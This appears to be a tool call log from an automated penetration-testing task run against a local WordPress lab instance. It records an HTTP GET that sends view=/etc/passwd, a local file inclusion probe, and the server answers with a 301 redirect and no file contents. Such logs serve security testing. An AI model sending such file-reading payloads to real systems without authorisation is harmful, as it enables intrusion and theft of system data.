# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-11
- **Identifier**: lfi_param_view_test
- **Call ID**: 3EskUnxL9BNyKbRTwtF3V7Jp6CY

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: view=/etc/passwd
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32905/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32905/)
[info] request packet (191 bytes):
GET /?view=%2Fetc%2Fpasswd HTTP/1.1
Host: 127.0.0.1:32905
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32905 is open
[info] dns: 232ns, connect: 335.806µs, server: 35.387427ms, total: 36.061223ms
[info] response: HTTP/1.1 301 Moved Permanently (body size: 0)
[info] request packet [size:191] saved to /home/djx/yakit-projects/temp/http-request-2592300974.txt
[info] response packet [size:264] saved to /home/djx/yakit-projects/temp/http-response-3313607873.txt
[info] response packet (264 bytes):
HTTP/1.1 301 Moved Permanently
Date: Tue, 09 Jun 2026 03:11:22 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
X-Redirect-By: WordPress
Location: http://127.0.0.1/?view=%2Fetc%2Fpasswd
Content-Type: text/html; charset=UTF-8
Content-Length: 0


``````````

## STDERR

(empty)
